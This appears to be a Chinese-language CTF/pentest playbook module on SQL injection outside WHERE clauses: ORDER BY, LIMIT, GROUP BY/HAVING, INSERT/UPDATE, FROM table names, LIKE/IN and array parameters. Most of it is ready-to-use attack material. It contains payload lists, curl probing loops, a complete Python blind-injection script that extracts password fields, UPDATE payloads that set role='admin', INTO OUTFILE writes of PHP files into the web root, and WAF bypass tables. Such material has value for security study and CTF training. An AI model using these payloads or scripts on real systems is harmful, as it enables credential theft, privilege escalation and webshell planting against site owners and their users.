---
title: 注入上下文纵深：ORDER BY、LIMIT、GROUP BY 与 INSERT/UPDATE、FROM、数组参数
categories: ["web"]
topics: ["ORDER BY 注入", "LIMIT 与 PROCEDURE ANALYSE", "GROUP BY/HAVING 报错", "INSERT/UPDATE 上下文", "FROM 表名与 LIKE/IN", "JSON 与数组参数"]
signals: ["sort= 或 orderby= 参数", "Unknown column in 'order clause'", "ORDER BY position N is not in select list", "ids[]=1 数组参数", "LIMIT 1 procedure analyse", "Incorrect number of result columns"]
load_when: 注入点落在 ORDER BY/sort、LIMIT/page、GROUP BY/HAVING、INSERT 的 VALUES、UPDATE 的 SET、FROM 表名、LIKE/IN 列表，或 ids[]/JSON 数组参数上，而不是 WHERE 的布尔位置时加载。
---

# 注入上下文纵深：非 WHERE 位置怎么打

> **适用版本**：MySQL 5.7–8.4、PostgreSQL 9.6–17、SQL Server 2012–2022、Oracle 11g–23c、SQLite 3.24+；`PROCEDURE ANALYSE()` 自 5.7.18 废弃、8.0 移除
> **最后更新**：2026-12-06
> **覆盖**：ORDER BY 表达式/位置/`FIELD()`、LIMIT 与 `PROCEDURE ANALYSE`、GROUP BY/HAVING、INSERT 与 `ON DUPLICATE KEY UPDATE`、UPDATE 的 SET、FROM 表名、LIKE/IN、JSON 与 `ids[]`、列数二分
> **参考**：见文末「参考来源」

## 识别与 Triage

**第一信号**：参数名就是上下文提示:`sort`/`orderby`/`dir`/`limit`/`page`/`size`/`ids[]`，值形态 `id desc`、`id,1`、`(select 1)`、`field(id,3,1,2)`。这些位置**没有布尔上下文**，`AND 1=1` 只会报错，别套 `web-sqli.md` 的 WHERE 手册。

报错指纹几乎可定上下文：`Unknown column 'x' in 'order clause'`（MySQL 1054）、`ORDER BY position 5 is not in select list`（PG）、`1st ORDER BY term out of range`（SQLite）、`Msg 108 ... ORDER BY position number 5 is out of range`（MSSQL）、`ORA-01785`（Oracle）。行为信号：改 `sort` 后**顺序变了行数没变**；改 `dir`/`size` 后响应长度变了；写接口（注册/改资料/导入）`'` 报错但 `SELECT` 不报错。

```bash
# 1) 是否进入 ORDER BY
for p in "id" "id,1" "(select 1)" "IF(1=1,id,-id)"; do printf '%-16s' "$p"; curl -s -G --data-urlencode "sort=$p" "http://T/list" | head -c 160; echo; done
# 2) 布尔对照：顺序是否翻转（比行数可靠）
diff <(curl -s -G --data-urlencode "sort=IF(1=1,id,-id)" "http://T/list" | head -5) <(curl -s -G --data-urlencode "sort=IF(1=2,id,-id)" "http://T/list" | head -5) && echo "无差异→换通道"
# 3) 时间通道（ORDER BY 里子查询求值次数不定，按总耗时判）
curl -s -o /dev/null -w '%{time_total}\n' -G --data-urlencode "sort=IF(1=1,(select 1 from (select sleep(3))a),1)" "http://T/list"
```

| 现象 | 推断 |
| --- | --- |
| `Unknown column '1' in 'order clause'` | 进了 ORDER BY，`ORDER BY N` 二分可用 |
| 加 `,1` 仍正常返回 | ORDER BY 收表达式，可直接塞 `IF()`/子查询 |
| `error ... near 'LIMIT'` | 注入点在 LIMIT 前，语句尾部可接 `INTO OUTFILE`/`PROCEDURE` |
| `LIMIT (SELECT 1)` 报 1064 | MySQL 只收整数字面量；PG/SQLite 允许表达式 |
| 提交后跳详情页且落库 | INSERT/UPDATE 上下文，转报错/affected rows 二值 |
| `ids[]=1&ids[]=2` 返回两条 | 数组被 implode 进 `IN (...)`，每个元素都是注入点 |

## 核心知识点

### 1. 为什么非 WHERE 位置是另一个游戏

WHERE 里的 payload 制造「真值」，非 WHERE 位置制造「**值/表达式**」：

| 位置 | 语法期望 | 能塞什么 | 不能塞什么 |
| --- | --- | --- | --- |
| `WHERE x = [ ]` | 谓词 | `AND 1=1`、`UNION`、子查询 | — |
| `ORDER BY [ ]` | 列引用或表达式 | `IF()`、`CASE`、子查询、`FIELD()` | 布尔谓词、`UNION` |
| `LIMIT [ ]` | 非负整数 | 见 §3（方言差异极大） | MySQL 连表达式都不收 |
| `GROUP BY/HAVING [ ]` | 表达式 / 聚合后谓词 | 报错函数、HAVING 可用列别名 | 直接 `AND 1=1` |
| `VALUES ( [ ] )` | 值列表 | 闭合后塞子查询、`ON DUPLICATE KEY UPDATE` | `UNION`（需堆叠） |
| `FROM [ ]` | 标识符 | 表名后接 `WHERE 1=1-- `、`JOIN (SELECT ...)` | 裸子查询（MySQL 派生表须有别名） |

关键推论：**ORDER BY 位置基本没有 UNION 通道**——它位于语句尾部，`UNION SELECT` 必须出现在之前，只剩「排序表达式 / 报错 / 时间」三条路；要用 UNION 得先闭合整个 ORDER BY（`-- `、`#`）或靠堆叠。

### 2. ORDER BY：四种可用写法与判读

```sql
' ORDER BY IF(1=1,id,name)-- -                                   -- (a) 布尔→排序键翻转，最稳
' ORDER BY IF((SELECT ASCII(SUBSTR(database(),1,1))>100),id,name)-- -
' ORDER BY (CASE WHEN (SELECT 1)=1 THEN id ELSE name END)-- -     -- (b) IF 被过滤时
' ORDER BY IF(1=1,(SELECT 1 FROM (SELECT SLEEP(3))a),1)-- -       -- (c) 时间通道
' ORDER BY FIELD(id,3,1,2)-- -                                    -- (d) 先确认可控（顺序变 3,1,2）
' ORDER BY FIELD(id,IF(1=1,1,2))-- -                              -- 真假分支排序键不同
' ORDER BY IF(1=1, id, extractvalue(1,concat(0x7e,(SELECT user()))))-- -   -- 假分支必报错
```

判读：①**顺序差异**——取前 3 条 `id`，真假分支顺序不同即命中（需 ≥2 行）；②**报错差异**——上表末条假分支必进 `extractvalue`；③**总耗时**——只看 `time_total`。**不要**用行数判定：ORDER BY 改顺序不改行数。

### 3. LIMIT 位置：方言差异决定能不能注入

| 方言 | 分页语法 | 能否塞表达式 | 实用打法 |
| --- | --- | --- | --- |
| MySQL | `LIMIT n[,m]` | **不能**（只收整数字面量） | 尾部接 `PROCEDURE ANALYSE()`、`INTO OUTFILE`、`FOR UPDATE`；或堆叠 |
| PostgreSQL | `LIMIT expr` | 能（任意表达式，返回 bigint） | `LIMIT (SELECT CASE WHEN cond THEN 1 ELSE 100000000 END)` 时间盲注 |
| SQLite | `LIMIT expr OFFSET expr` | 能 | `LIMIT 1 OFFSET (SELECT ...)` |
| SQL Server | `TOP (expr)` / `OFFSET n ROWS` | `TOP` 收表达式、不收子查询 | `TOP (CASE WHEN cond THEN 1 ELSE 100 END)` |
| Oracle | `ROWNUM` / 12c+ `FETCH FIRST n ROWS` | `ROWNUM` 在 WHERE 里→可子查询 | `WHERE ROWNUM<=(SELECT ...)`，回到 WHERE 语义 |

MySQL 的尾部从句最关键：

```sql
' LIMIT 1,1 PROCEDURE ANALYSE()-- -                 -- 5.7.18 起废弃，8.0 已移除
' LIMIT 1,1 PROCEDURE ANALYSE(1,1)-- -              -- 参数：样例数、内存上限
' LIMIT 1 INTO OUTFILE '/var/www/html/a.php'-- -    -- 顺序是 ... LIMIT ... INTO OUTFILE
' LIMIT 1 INTO OUTFILE '\\\\10.10.14.7\\share\\x.txt'-- -   -- Windows UNC，需 FILE
```

判读：`PROCEDURE ANALYSE` 命中时返回列按列展开（出现 `max_length`/`min_value`）；`INTO OUTFILE` 命中时返回 0 行并出现 `Can't create/write to file`（目录不可写）或 `File '...' already exists`（1086）。

### 4. GROUP BY / HAVING：聚合错误回显

```sql
-- MySQL：主键冲突把值带进报错（information_schema.tables 行数要够）
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
-- PostgreSQL：除零 22012，值直接进报错
' AND 1=(SELECT 1/(CASE WHEN (SELECT 1)=1 THEN 0 ELSE 1 END))-- -
-- HAVING 里可用 SELECT 别名（MySQL 扩展），是第二条布尔通道
' HAVING (SELECT SUBSTR(password,1,1) FROM users LIMIT 1)='a'-- -
```

版本坑：`ONLY_FULL_GROUP_BY`（5.7.5 起默认开启）拒绝非聚合列，不改写只会报 1055；`GROUP BY` 里的 `SLEEP()` 可能被优化器合并，时间通道优先 `ORDER BY`/`WHERE`。

### 5. INSERT / UPDATE：没有结果集的上下文

`INSERT INTO msg(title,body) VALUES('$t','$b')` 的闭合不是「引号+谓词」，而是**闭合元组再补值/补行**：

```sql
-- 值位注入：把第二列变成子查询（列数必须匹配）
t=x',(SELECT version()))-- -      --> VALUES('x',(SELECT version()))-- -','...')
-- 多行插入：一列提数据，另一列占位
t=x'),((SELECT group_concat(table_name) FROM information_schema.tables),'y')-- -
-- ON DUPLICATE KEY UPDATE：INSERT 变 UPDATE（需唯一索引；affected rows 1=插入 2=更新）
INSERT INTO users(username,password) VALUES('admin','x') ON DUPLICATE KEY UPDATE password='pwned'
-- INSERT ... SELECT：把数据搬到你能读的地方（需堆叠或本就在 INSERT 上下文）
INSERT INTO outbox(body) SELECT password FROM users
```

`UPDATE` 的 SET 子句是最容易拿提权的位置：

```sql
-- 原句 UPDATE users SET name='$n' WHERE id=$id
n=',role='admin' WHERE id=1-- -    --> SET name='',role='admin' WHERE id=1-- -' WHERE id=...
n=',password=(SELECT password FROM users WHERE username='admin')-- -
```

INSERT/UPDATE **没有结果集**，通道只有堆叠、报错、时间、affected rows 二值；写「与旧值相同」时 affected rows 为 0，先改成不同的值。

### 6. FROM / 表名与列名注入

```sql
FROM $t  +  t=users WHERE 1=1--          --> FROM users WHERE 1=1--
FROM `$t` +  t=users` WHERE 1=1--        --> 反引号包裹时先闭合反引号
FROM $t  +  t=(SELECT * FROM users)x     --> MySQL 派生表必须有别名
```

判读：报错含完整库名（`Table 'appdb.xxx' doesn't exist`）即拼接生效；`ORDER BY $col` 的 `col=(SELECT 1)` 是表达式而非标识符，通常直接可打。

### 7. LIKE 与 IN：被忽略的注入面

```sql
q=' OR 1=1-- -                   -- WHERE name LIKE '%$q%' → LIKE '%' OR 1=1-- -%'
' AND password LIKE 'a%'-- -     -- 前缀盲注，比 SUBSTR 快且能吃到索引
' AND password LIKE '____'-- -   -- 下划线=单字符，可测长度
' AND password LIKE '%\_%' ESCAPE '\'-- -   -- 默认转义符是反斜杠
```

`IN` 列表三种闭合：`IN ($ids)`→`1) OR 1=1-- `；`IN ('$ids')`→`') OR 1=1-- `；`IN ($a,$b)`→`1) UNION SELECT ...-- `。`implode(',')` 进来时**每个元素**都是独立注入点。

### 8. JSON / 数组参数与列数二分

```bash
GET /list?ids[]=1) OR 1=1--                                    # PHP 数组 → implode
POST /api/search {"sort":"id","dir":"desc, (SELECT 1 FROM (SELECT SLEEP(3))a)"}
```

列数二分看方言报错基线：

| 方言 | 超界报错 | UNION 列数不匹配 |
| --- | --- | --- |
| MySQL | `Unknown column '5' in 'order clause'` | `The used SELECT statements have a different number of columns`（1222） |
| PostgreSQL | `ORDER BY position 5 is not in select list` | `each UNION query must have the same number of columns` |
| SQLite | `1st ORDER BY term out of range - should be between 1 and 3` | `SELECTs to the left and right of UNION do not have the same number of result columns` |
| SQL Server | `Msg 108 ... ORDER BY position number 5 is out of range` | `Msg 205 All queries combined using a UNION ... must have an equal number of expressions` |
| Oracle | `ORA-01785: ORDER BY item must be the number of a SELECT-list expression` | `ORA-01789: query block has incorrect number of result columns` |

## 攻击链与解题流程

### Step 1 定位上下文，别急着上 payload

**目的**：判断注入值落在 WHERE / ORDER BY / LIMIT / VALUES / FROM 哪一段，决定后续通道集合。
**命令**
```bash
for p in "1" "1'" "1,1" "id desc" "(select 1)" "1) -- " "1-- -"; do
  printf '%-12s ' "$p"; curl -s -o /tmp/o -w '%{http_code} %{size_download} ' -G --data-urlencode "sort=$p" "http://T/list"; head -c 120 /tmp/o | tr -d '\n'; echo
done
```
**失败分支**
- 全部同一页面：参数未进 SQL 或被白名单（`in_(id,name,created_at)`）——转看其它参数。
- 全部 500 且无细节：用时间通道做存在性判定。
- 只有 `1'` 报错：是字符型 WHERE/VALUES，不是 ORDER BY。

### Step 2 定方言与列数

**目的**：拿到 `ORDER BY N` 的边界，同时确认方言（决定 `SLEEP`/`pg_sleep`/`WAITFOR`）。
**命令**
```bash
lo=1; hi=30
while [ $lo -le $hi ]; do
  mid=$(( (lo+hi)/2 ))
  if curl -s -G --data-urlencode "sort=1 ORDER BY $mid" "http://T/list" | grep -qiE "unknown column|not in select list|out of range|ORA-01785|Msg 108"; then hi=$((mid-1)); else lo=$((mid+1)); fi
done
echo "列数 ≈ $((lo-1))"
```
**失败分支**
- 全不报错：`N` 被当常量表达式，改 `ORDER BY (SELECT 1)` 递增或 `UNION SELECT NULL,...` 递增。
- 报错被 WAF 统一改写：用 Step 3 的布尔通道代替报错通道。

### Step 3 建通道：布尔优先，时间兜底

**目的**：在 ORDER BY 上建立稳定的真/假判定，作为取数底座。
**命令**
```bash
curl -s -G --data-urlencode "sort=IF(1=1,id,-id)" "http://T/list" | head -3 > a.txt
curl -s -G --data-urlencode "sort=IF(1=2,id,-id)" "http://T/list" | head -3 > b.txt
diff a.txt b.txt >/dev/null && echo "顺序不变：换 CASE 换列或时间通道" || echo "布尔通道 OK"
curl -s -o /dev/null -w '%{time_total}\n' -G --data-urlencode "sort=IF(1=1,(SELECT 1 FROM (SELECT SLEEP(2))a),1)" "http://T/list"
```
**失败分支**
- 结果集只有 1 行：ORDER BY 无可观测顺序，只能走时间/报错。
- `SLEEP` 被过滤：MySQL 换 `BENCHMARK(5000000,MD5(1))`，PG 换 `pg_sleep`，MSSQL 换 `WAITFOR`（需堆叠），Oracle 换 `DBMS_PIPE.RECEIVE_MESSAGE`。
- 两边都超时：延时降到 1s，用 5 次中位数判定。

### Step 4 取数：先长度、再字符、最后校验

**目的**：按「长度 → 逐字符 → 交叉验证」拖字段，避免盲注跑偏。
**命令**
```bash
# 长度（二分比线性快一个量级）
curl -s -G --data-urlencode "sort=IF((SELECT LENGTH(password) FROM users LIMIT 1)>8,id,-id)" "http://T/list" | head -1
# 字符（等值判断；配合 §7 的 LIKE 前缀法可再快一倍）
curl -s -G --data-urlencode "sort=IF((SELECT SUBSTR(password,1,1) FROM users LIMIT 1)='a',id,-id)" "http://T/list" | head -1
# 校验：拿到的串回填做全等判断，必须为真
curl -s -G --data-urlencode "sort=IF((SELECT password FROM users LIMIT 1)='<已得串>',id,-id)" "http://T/list" | head -1
```
**失败分支**
- 长度一直为 0：字段是 NULL 或 `LIMIT 1` 选错行——加 `ORDER BY id` 定行。
- 某些字符永久判假：排序受大小写/字符集影响，改 `BINARY`/`ASCII()` 比较。
- 耗时累积过长：多线程按位并行，但会显著提高 WAF 命中率。

### Step 5 从读升级到写：改数据或落文件

**目的**：把「能读」变成「能改/能落地」，决定最终得分路径。
**命令**
```bash
curl -s -G --data-urlencode "name=',role='admin' WHERE id=1-- -" "http://T/profile/update"   # 改数据
curl -s -G --data-urlencode "sort=1 LIMIT 1 INTO OUTFILE '/var/www/html/x.php'-- -" "http://T/list?sort=x"  # 落文件
curl -s "http://T/list?sort=1;INSERT INTO outbox SELECT password FROM users-- -"              # 堆叠
```
**失败分支**
- `FILE` 权限缺失 / `secure_file_priv` 非空：转 `general_log` 写 shell（见 `web-sql-writefile-rce.md`）。
- 堆叠被驱动拒绝：只能借应用功能把数据搬出去（导出、邮件、头像 URL）。
- `affected rows=0`：写成与旧值相同，改成确定不同的值再判。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `IF()` 被过滤 | WAF 拦 `if(` | 换 `CASE WHEN ... END`、`ELT()`、`FIELD()` |
| 逗号被过滤 | 多列排序、`LIMIT 1,1` | 子查询/JOIN 替代多列；`LIMIT 1 OFFSET 1` 替代逗号 |
| 列名未知 | 只有排序可控 | 直接用 `ORDER BY N` 位置数，绕开列名 |
| MySQL 8 无 `PROCEDURE ANALYSE` | 目标 8.0+ | 换 `information_schema` + 报错；该语法仅 5.7 及以前 |
| LIMIT 只收整数 | MySQL 拒绝子查询 | 打语句尾部（`INTO OUTFILE`/`FOR UPDATE`）或堆叠 |
| ORDER BY 尾部接 UNION | 语法错 | 先 `-- ` 结束原语句，再靠堆叠开新语句 |
| `GROUP BY` 报 1055 | `ONLY_FULL_GROUP_BY` | 非聚合列包 `ANY_VALUE()` 或 `MAX()` |
| 数组参数被 implode | `ids[]=1) OR 1=1-- ` | 每个元素独立注入；注意末元素后无逗号 |
| 列数不匹配被吞 | UNION 全返回空 | 用 `ORDER BY N` 二分，别用 UNION 试错 |

## 工具与脚本模板

### 依赖与版本

| 工具/库 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| python | 3.11+ | 盲注脚本主体 | 标准库即可 |
| requests | 2.32.x | HTTP 会话 | `Session()` 复用连接减少抖动 |
| curl | 8.x | 手工探针 | 必用 `--data-urlencode`，手写编码最易错 |

### 模板一：ORDER BY 布尔盲注（python）

```python
import sys, requests

BASE, PARAM = "http://T/list", "sort"
S = requests.Session(); S.headers.update({"User-Agent": "Mozilla/5.0"})

def raw(expr): return S.get(BASE, params={PARAM: expr}, timeout=10).text

T, F = raw("IF(1=1,id,-id)-- -"), raw("IF(1=2,id,-id)-- -")
if T == F: sys.exit("顺序通道不可用（结果集可能只有 1 行）")

def is_true(cond):
    b = raw(f"IF(({cond}),id,-id)-- -")
    if b == T: return True
    if b == F: return False
    raise RuntimeError("真/假无法区分，payload 可能被拦：" + cond[:60])

def extract(expr, maxlen=64):
    lo, hi = 0, maxlen
    while lo < hi:                                  # 二分长度
        mid = (lo + hi + 1) // 2
        lo, hi = (mid, hi) if is_true(f"LENGTH(({expr}))>={mid}") else (lo, mid - 1)
    out = ""
    for i in range(1, lo + 1):                      # 二分字符码
        a, b = 32, 126
        while a < b:
            mid = (a + b) // 2
            a, b = (mid + 1, b) if is_true(f"ASCII(SUBSTR(({expr}),{i},1))>{mid}") else (a, mid)
        out += chr(a)
    return out

if __name__ == "__main__":
    e = sys.argv[1] if len(sys.argv) > 1 else "SELECT password FROM users LIMIT 1"
    v = extract(e); assert is_true(f"({e})='{v}'"), "回填校验失败"
    print(v)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `AND 1=1` 塞进 ORDER BY | 语法错，误判「无注入」 | 先发 `ORDER BY 1` 与 `ORDER BY IF(1=1,id,-id)`，能排序即注入 |
| 用行数变化判 ORDER BY 布尔 | 真/假行数相同，判定永远为假 | 比较前 3 行 id 顺序 |
| 认为 `ORDER BY N` 一定报错 | 某些方言接受常量，二分跑空 | 同时看响应内容是否变化 |
| 在 MySQL `LIMIT` 里塞子查询 | 一律 1064 | 先定方言；MySQL 只认整数字面量 |
| 以为 `PROCEDURE ANALYSE` 到处能用 | 8.0 直接语法错 | 先取 `VERSION()`；8.0+ 换报错/元数据通道 |
| `ON DUPLICATE KEY UPDATE` 不生效 | 无唯一键，永远走插入 | 看 affected rows 是 1 还是 2 |
| 忽略 `ONLY_FULL_GROUP_BY` | 报 1055 而非目标错误 | `SELECT @@sql_mode`；非聚合列用 `ANY_VALUE()` |
| `INTO OUTFILE` 重复写同路径 | `File ... already exists`（1086） | 每次换文件名 |
| 时间盲注按行数估延时 | ORDER BY 子查询只求值一次 | 只看 `time_total`，取 5 次中位数 |
| `UPDATE` 影响 0 行就当失败 | 值相同也返回 0 | 写确定不同的值再判 |

## 进阶方向

- MySQL 8.0 的 `/*+ SET_VAR(group_concat_max_len=1000000) */` hint 不堆叠也能改会话变量，直接影响 `group_concat` 截断（见 `web-mysql-specific-tricks.md`）。
- 通用注入流程、五方言对照、WAF 绕过、二次注入请回看 `web-sqli.md`、`web-sqli-waf-bypass.md`、`web-sqli-second-order.md`；本文只负责「非 WHERE 位置」。

## 参考来源

1. MySQL 8.0 Reference Manual — SELECT（`ORDER BY`/`LIMIT`/`INTO OUTFILE` 子句顺序）— https://dev.mysql.com/doc/refman/8.0/en/select.html （访问于 2026-12-06）
2. MySQL 5.7 Reference Manual — Using PROCEDURE ANALYSE（5.7.18 起废弃，8.0 移除）— https://dev.mysql.com/doc/refman/5.7/en/procedure-analyse.html （访问于 2026-12-06）
3. PostgreSQL Documentation — SELECT（`LIMIT` 接受任意表达式）— https://www.postgresql.org/docs/current/sql-select.html （访问于 2026-12-06）
4. Microsoft Learn — TOP (Transact-SQL) 与 OFFSET/FETCH — https://learn.microsoft.com/en-us/sql/t-sql/queries/top-transact-sql （访问于 2026-12-06）
5. SQLite — SELECT 语法图（`LIMIT expr OFFSET expr`）— https://sqlite.org/lang_select.html （访问于 2026-12-06）
6. MySQL 8.0 Reference Manual — INSERT ... ON DUPLICATE KEY UPDATE — https://dev.mysql.com/doc/refman/8.0/en/insert-on-duplicate.html （访问于 2026-12-06）
7. PayloadsAllTheThings — MySQL Injection（ORDER BY / LIMIT 段）— https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MySQL%20Injection.md （访问于 2026-12-06）
